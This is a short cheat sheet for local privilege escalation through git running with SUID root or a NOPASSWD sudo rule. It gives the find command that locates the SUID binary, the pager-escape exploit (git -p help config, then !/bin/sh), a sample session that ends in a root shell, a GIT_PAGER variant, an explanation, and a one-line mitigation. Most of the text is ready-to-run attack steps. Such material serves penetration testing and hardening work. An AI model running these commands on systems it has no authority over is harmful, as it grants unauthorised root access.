# SUID PrivEsc: git

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep git
```

Expected output:

```text
/usr/bin/git
# (Also works via sudo misconfiguration: sudo -l showing (ALL) NOPASSWD: /usr/bin/git)
```

# 2. Exploitation
the exploit/abuse command:

```bash
sudo git -p help config
```
(If git itself has the SUID bit, run git -p help config without sudo).

Inside the pager, type:

```text
!/bin/sh
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ sudo git -p help config      <-- opens pager (less)

!/bin/sh             <-- escape from pager to root shell

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command chain: sudo git -p help config → !/bin/sh

git -p help config -> -p forces git to use a pager (less / more) to display the help text. Because git is invoked via sudo (or has SUID root), the pager process inherits EUID=0.

!/bin/sh -> Inside less, ! executes an arbitrary shell command. Because less is running as root, /bin/sh spawns as root.

(Alternative if less is set as $PAGER / GIT_PAGER=sh:)

```bash
sudo GIT_PAGER='/bin/sh -p' git -p help config
```

# 4. Mitigation (How to fix it)
Remove the SUID bit (or remove the NOPASSWD sudo rule):

```bash
chmod u-s /usr/bin/git
```
